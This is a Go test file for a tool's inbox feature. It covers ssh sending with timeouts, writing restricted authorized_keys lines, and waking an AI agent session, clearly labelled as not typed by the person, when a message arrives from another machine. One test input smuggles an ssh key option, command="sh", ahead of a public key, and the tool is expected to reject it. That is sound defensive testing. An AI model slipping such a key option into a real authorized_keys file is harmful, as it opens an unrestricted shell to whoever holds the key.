			t.Errorf("ssh ran without -o %s:\n%s", want, args)
		}
	}

	// A send that does not end is stopped, and says so.
	w, dir = sendWorld(t)
	w.o.SendWait = 300 * time.Millisecond
	if err := os.WriteFile(filepath.Join(dir, "sleep"), []byte("5"), 0o600); err != nil {
		t.Fatal(err)
	}
	start := time.Now()
	r := w.gnosh("", "inbox", "send", "box2", "hello")
	if r.code == 0 || !strings.Contains(r.err, "ssh did not end within 300ms, and was stopped: whether box2 kept the message is not known") || time.Since(start) > 4*time.Second {
		t.Errorf("a send that does not end: %d after %s\n%s", r.code, time.Since(start), r.err)
	}
}

func TestAllowPrintsAndWritesTheLine(t *testing.T) {
	w := newWorld(t)
	w.o.Gnosh = "/opt/bin/gnosh"
	key := testKey(t, 7)
	k := mustParse(t, key)
	want := `restrict,command="/opt/bin/gnosh inbox take --from box2" ` + k.Type + " " + k.Data + " gnosh-inbox-from-box2\n"

	r := w.gnosh("", "inbox", "allow", "box2", key)
	if r.code != 0 || r.out != want {
		t.Fatalf("allow: %d\n%q\nwant %q\n%s", r.code, r.out, want, r.err)
	}
	// As separate words, from a .pub file, and from standard input.
	pub := filepath.Join(t.TempDir(), "key.pub")
	if err := os.WriteFile(pub, []byte(key+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	for _, r := range []ran{
		w.gnosh("", append([]string{"inbox", "allow", "box2"}, strings.Fields(key)...)...),
		w.gnosh("", "inbox", "allow", "box2", pub),
		w.gnosh(key+"\n", "inbox", "allow", "box2", "-"),
	} {
		if r.code != 0 || r.out != want {
			t.Errorf("allow: %d %q %q", r.code, r.out, r.err)
		}
	}
	if _, err := os.Stat(filepath.Join(w.Home, ".ssh")); err == nil {
		t.Error("allow without --write made ~/.ssh")
	}

	r = w.gnosh("", "inbox", "allow", "box2", key, "--write")
	path := filepath.Join(w.Home, ".ssh", "authorized_keys")
	if data, _ := os.ReadFile(path); r.code != 0 || string(data) != want || !strings.Contains(r.out, "Added to") {
		t.Fatalf("allow --write: %d %q %q; the file holds %q", r.code, r.out, r.err, data)
	}
	r = w.gnosh("", "inbox", "allow", "box2", key, "--write")
	if data, _ := os.ReadFile(path); r.code != 0 || string(data) != want || !strings.Contains(r.out, "already") {
		t.Errorf("allow --write again: %d %q; the file holds %q", r.code, r.out, data)
	}
	r = w.gnosh("", "inbox", "senders")
	if r.code != 0 || !strings.Contains(r.out, "box2") || !strings.Contains(r.out, k.Fingerprint()) || !strings.Contains(r.out, "is not there") || !strings.Contains(r.out, "a key in ~/.ssh/authorized_keys2, in another file sshd_config's AuthorizedKeysFile names, or given by its AuthorizedKeysCommand is not listed here") {
		t.Errorf("senders: %d %q", r.code, r.out)
	}

	for _, args := range [][]string{
		{"inbox", "allow", "AI2", key},
		{"inbox", "allow", "box2", `command="sh" ` + key},
		{"inbox", "allow", "box2", "ssh-ed25519"},
		{"inbox", "allow", "box2", key, "--addresses", "a b"},
		{"inbox", "send", "box2", "hi", "--replace"},
		{"inbox", "pair", "box2", "--addresses", "10.0.0.1"},
	} {
		if r := w.gnosh("", args...); r.code == 0 {
			t.Errorf("%q: printed %q", args, r.out)
		}
	}

	// A name is one machine's: another key for box2 goes in only with
	// --replace, in the place of the old line.
	k2 := mustParse(t, testKey(t, 8))
	r = w.gnosh("", "inbox", "allow", "box2", testKey(t, 8), "--write")
	if r.code == 0 || !strings.Contains(r.err, "already lets another key ("+k.Fingerprint()+") in as box2") || !strings.Contains(r.err, "--replace") {
		t.Errorf("allow of another key for box2: %d %q", r.code, r.err)
	}
	r = w.gnosh("", "inbox", "allow", "box2", testKey(t, 8), "--write", "--replace")
	want2 := `restrict,command="/opt/bin/gnosh inbox take --from box2" ` + k2.Type + " " + k2.Data + " gnosh-inbox-from-box2\n"
	if data, _ := os.ReadFile(path); r.code != 0 || string(data) != want2 || !strings.Contains(r.out, "It took the place of 1 line that let box2 or this key in before.") {
		t.Errorf("allow --replace: %d %q %q; the file holds %q", r.code, r.out, r.err, data)
	}

	// The addresses a key may come from.
	r = w.gnosh("", "inbox", "allow", "desk", testKey(t, 9), "--addresses", "10.0.0.0/8,!10.0.0.5")
	if r.code != 0 || !strings.HasPrefix(r.out, `restrict,from="10.0.0.0/8,!10.0.0.5",command="/opt/bin/gnosh inbox take --from desk" `) {
		t.Errorf("allow --addresses: %d %q %q", r.code, r.out, r.err)
	}

	// A key's file is read as a plain file of 16 KiB at most: not a device
	// that never ends, nor a file too long to be a key.
	big := filepath.Join(t.TempDir(), "big.pub")
	if err := os.WriteFile(big, []byte(strings.Repeat("x", maxKeyFile+1)), 0o600); err != nil {
		t.Fatal(err)
	}
	for _, file := range []string{"/dev/zero", big} {
		start := time.Now()
		r := w.gnosh("", "inbox", "allow", "box2", file)
		if r.code == 0 || !strings.Contains(r.err, "no public key's file") || time.Since(start) > 5*time.Second {
			t.Errorf("allow of %s: %d %q after %s", file, r.code, r.err, time.Since(start))
		}
	}
}

// front is a front end as a test attaches it: it keeps the events it is
// told, and the test drives the session.
type front struct {
	run func(ctx context.Context, c app.SessionControls, f *front) int

	mu     sync.Mutex
	events []any
}

func (f *front) Event(ev any) {
	f.mu.Lock()
	f.events = append(f.events, ev)
	f.mu.Unlock()
}

func (f *front) Run(ctx context.Context, c app.Controls) int {
	return f.run(ctx, c.(app.SessionControls), f)
}

// notices are the person's lines from the inbox.
func (f *front) notices() []string {
	f.mu.Lock()
	defer f.mu.Unlock()
	var out []string
	for _, ev := range f.events {
		if n, ok := ev.(*agent.NoticeEvent); ok && n.Source == partSource {
			out = append(out, n.Text)
		}
	}
	return out
}

// requestText is what a request to the model says, its messages' text one
// after the other, as the model reads it.
func requestText(r apptest.Request) string {
	var b strings.Builder
	for _, m := range r.Messages() {
		switch content := m["content"].(type) {
		case string:
			b.WriteString(content + "\n")
		case []any:
			for _, part := range content {
				if p, ok := part.(map[string]any); ok {
					if text, ok := p["text"].(string); ok {
						b.WriteString(text + "\n")
					}
				}
			}
		}
	}
	return b.String()
}

// A message wakes an idle session a person attends (item 471): a turn of
// its own, whose line says nobody typed it and whose request holds the
// message's block; the hold begins, and the person's next prompt, which
// is told nothing again, ends it.
func TestASessionHearsAMessageAndIsWokenByIt(t *testing.T) {
	w := newWorld(t)
	w.Model.Add(apptest.Reply{Text: "Noted."}, apptest.Reply{Text: "Still noted."})
	var woke string
	f := &front{run: func(ctx context.Context, c app.SessionControls, f *front) int {
		m, err := w.box().Put(ctx, "box2", "the nightly backup is done: ~/backups/today.tar")
		if err != nil {
			t.Error(err)
			return 1
		}
		deadline := time.Now().Add(10 * time.Second)
		for len(w.Model.Requests()) == 0 && time.Now().Before(deadline) {
			time.Sleep(10 * time.Millisecond)
		}
		if err := c.Wait(ctx); err != nil {
			t.Error(err)
		}
		reqs := w.Model.Requests()
		if len(reqs) != 1 {
			t.Errorf("the message made %d requests, want the one of the turn it woke", len(reqs))
			return 1
		}
		woke = requestText(reqs[0])
		if n := strings.Count(woke, m.ID); n != 1 {
			t.Errorf("the woken turn's request names the message %d times, want once", n)
		}
		if n := f.notices(); len(n) != 2 || !strings.Contains(n[0], "A message from box2 came") || !strings.HasPrefix(n[1], "Inbox hold: a message from box2 came") {
			t.Errorf("the person was shown %q", n)
		}
		if _, err := c.Submit(agent.Prompt{Text: "what came in?"}); err != nil {
			t.Error(err)
		}
		if err := c.Wait(ctx); err != nil {
			t.Error(err)
		}
		reqs = w.Model.Requests()
		if len(reqs) != 2 || strings.Count(requestText(reqs[1]), m.ID) != 1 {
			t.Errorf("the person's prompt: %d requests, the message %d times in the last", len(reqs), strings.Count(requestText(reqs[len(reqs)-1]), m.ID))
		}
		if n := f.notices(); len(n) != 3 || !strings.HasPrefix(n[2], "The inbox hold is over: you typed.") {
			t.Errorf("the person was shown %q", n)
		}
		return 0
	}}
	o := w.options(nil, nil)
	o.StdinIsTerminal, o.StdoutIsTerminal = true, true
	o.Signals = make(chan os.Signal, 4)
	o.Interactive = func(app.FrontendInfo) app.Frontend { return f }
	if r := w.runWith(o); r.code != 0 {
		t.Fatalf("the session: %d\n%s\n%s", r.code, r.out, r.err)
	}
	for _, want := range []string{"Nobody typed this turn", `<inbox-message-`, `from="box2"`, "the nightly backup is done: ~/backups/today.tar", "It comes from another machine."} {
		if !strings.Contains(woke, want) {
			t.Errorf("the woken turn's request does not hold %q:\n%s", want, woke)
		}
	}
	if all, _, _ := w.box().List(); len(all) != 1 || !all[0].Told {
		t.Errorf("the inbox holds %+v, want the message told", all)
	}
}
